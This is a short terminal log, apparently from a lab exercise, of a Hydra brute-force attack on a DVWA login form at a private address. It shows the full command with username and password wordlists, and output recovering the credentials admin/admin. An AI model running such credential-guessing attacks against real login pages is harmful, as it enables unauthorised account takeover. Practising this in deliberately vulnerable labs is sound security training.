## hydra 192.168.56.102 http-form-post "/dvwa/login.php:username=^USER^&password=^PASS^&Login=submit:Login failed" -L users.txt -P pass.txt 
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-24 08:15:38
[DATA] max 16 tasks per 1 server, overall 16 tasks, 156 login tries (l:12/p:13), ~10 tries per task
[DATA] attacking http-post-form://192.168.56.102:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=submit:Login failed
[80][http-post-form] host: 192.168.56.102   login: admin   password: admin
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-24 08:15:45

Guessing the password for user 'admin' was successful. The valid credentials are:
Username: admin
Password: admin